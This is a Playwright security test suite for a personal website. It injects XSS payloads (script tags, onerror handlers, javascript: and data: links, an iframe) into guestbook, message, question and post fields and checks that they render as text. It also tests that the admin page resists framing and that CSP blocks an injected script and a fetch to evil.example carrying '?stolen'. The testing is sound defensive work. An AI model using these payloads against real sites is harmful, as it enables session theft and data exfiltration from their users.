/**
 * What if somebody types code into every box there is? The first test switches the browser's own
 * protection off, to be sure the site doesn't lean on it. The last one pretends something got
 * into a page anyway, and checks that the browser refuses to go along.
 */
import type { Page } from "@playwright/test";
import { GUEST_COLOURS } from "../../src/lib/areas.ts";
import { expect, sql, test, visit } from "./setup.ts";

const RUN = "window.hacked=true";
const TEXTS = [
  `<script>${RUN}</script>`,
  `<img src=x onerror="${RUN}">`,
  `"><svg onload="${RUN}">`,
  `javascript:${RUN}`,
  `</script><script>${RUN}</script>`,
];
const BODY = [
  ...TEXTS,
  `[link](javascript:${RUN})`,
  `[link](JaVaScRiPt:${RUN})`,
  `[link](&#106;avascript:${RUN})`,
  `[link](data:text/html,<script>${RUN}</script>)`,
  `![picture](javascript:${RUN})`,
  `<iframe src="javascript:${RUN}"></iframe>`,
  `<a href="javascript:${RUN}">link</a>`,
  `<form action="https://evil.example"><button>Go</button></form>`,
  `## A heading <img src=x onerror="${RUN}">`,
  "```html\n" + `<img src=x onerror="${RUN}">` + "\n```",
  `| a | b |\n|---|---|\n| <img src=x onerror="${RUN}"> | [x](vbscript:x) |`,
].join("\n\n");

/** Anything on the page that could run or send something. Should always be an empty list. */
const danger = (page: Page) =>
  page.evaluate(() => {
    const found = "hacked" in window ? ["it ran"] : [];
    for (const element of document.querySelectorAll("*")) {
      if ([...element.attributes].some((attribute) => attribute.name.startsWith("on"))) found.push(`a handler on ${element.tagName}`);
      const address = element.getAttribute("href") ?? element.getAttribute("src") ?? element.getAttribute("action") ?? "";
      if (/^\s*(javascript|vbscript|data:text)/i.test(address)) found.push(`${element.tagName} ${address}`);
      if (["IFRAME", "OBJECT", "EMBED"].includes(element.tagName)) found.push(element.tagName);
      if (element.tagName === "FORM" && element.hasAttribute("action")) found.push("a form that sends elsewhere");
    }
    return found;
  });

async function plant() {
  for (const [i, text] of TEXTS.entries()) {
    const row = { name: `Guest ${i}`, message: text, colour: GUEST_COLOURS[0]!, status: "shown" };
    await sql`insert into public.guests ${sql(row)}`;
    await sql`insert into public.messages ${sql({ name: text, email: "visitor@example.com", body: BODY })}`;
    await sql`insert into public.questions ${sql({ name: text.slice(0, 40), question: `${text} is my question`, answer: BODY, status: "published", answered_at: new Date() })}`;
  }
  await sql`insert into public.posts ${sql({ title: TEXTS[1]!, slug: "hostile", summary: TEXTS[0]!, body: BODY, area: "security", kind: "article", tags: [TEXTS[1]!], status: "published", published_at: new Date() })}`;
}

test.describe("code typed into every box", () => {
  test.use({ bypassCSP: true, expected: [/Failed to load resource/] });

  test("is only ever text, to visitors and to the owner", async ({ page, admin }) => {
    await plant();
    await admin.reload();
    const owned = ["", "messages", "questions", "guests", "posts"];
    const [post] = await sql`select id from public.posts where slug = 'hostile'`;
    const [message] = await sql`select id from public.messages limit 1`;
    const [question] = await sql`select id from public.questions where question like '<img%' limit 1`;
    for (const address of [...owned, `posts/${post!.id}`, `messages/${message!.id}`, `questions/${question!.id}`]) {
      await admin.evaluate((to) => void (location.hash = `#/${to}`), address);
      await admin.waitForTimeout(400);
      expect(await danger(admin), `admin ${address}`).toEqual([]);
    }

    const payload = encodeURIComponent(TEXTS[1]!);
    for (const address of ["/blog/hostile/", "/blog/", "/ask/", "/guests/", "/", `/blog/?topic=${payload}`, `/blog/#${payload}`, "/blog/?topic=%E0%A4%A", `/${payload}/`]) {
      await visit(page, address);
      await page.waitForLoadState("networkidle");
      expect(await danger(page), address).toEqual([]);
    }
    await visit(page, "/blog/hostile/");
    await expect(page.getByRole("heading", { level: 1 })).toHaveText(TEXTS[1]!);
  });
});

test.describe("the admin inside another page", () => {
  test.use({ expected: [/favicon/] });

  test("doesn't open", async ({ page, baseURL }) => {
    // Chrome doesn't let a blank page show anything from this machine, so start from a plain file.
    await visit(page, "/robots.txt");
    await page.setContent(`<h1>Win a prize</h1><iframe src="${baseURL}admin/" width="900" height="600"></iframe>`);
    const inside = page.frameLocator("iframe");
    await expect(inside.getByRole("heading", { name: "Not in here" })).toBeVisible();
    await expect(inside.getByLabel("Password")).toHaveCount(0);
    await inside.getByRole("link", { name: "Open it by itself" }).click();
    await expect(page.getByLabel("Password")).toBeVisible();
  });
});

test.describe("code that got into a page anyway", () => {
  test.use({ expected: [/Content Security Policy|Failed to load resource/] });

  test("isn't run, and can't call anybody", async ({ page }) => {
    for (const address of ["/", "/admin/", "/labs/order-book/"]) {
      await visit(page, address);
      const got = await page.evaluate(async () => {
        const ran: string[] = [];
        Object.assign(window, { ran });
        const add = (tag: string, properties: Record<string, string>) => document.body.append(Object.assign(document.createElement(tag), properties));
        add("script", { textContent: "window.ran.push('a script')" });
        add("script", { src: "https://evil.example/code.js" });
        add("div", { innerHTML: `<img src="x" onerror="window.ran.push('a handler')">` });
        const link = Object.assign(document.createElement("a"), { href: "javascript:window.ran.push('a link')" });
        document.body.append(link);
        link.click();
        try {
          await fetch("https://evil.example/?stolen", { mode: "no-cors" });
          ran.push("a call to a stranger");
        } catch {
          // Refused, as it should be.
        }
        await new Promise((resolve) => setTimeout(resolve, 300));
        return ran;
      });
      expect(got, address).toEqual([]);
    }
  });
});
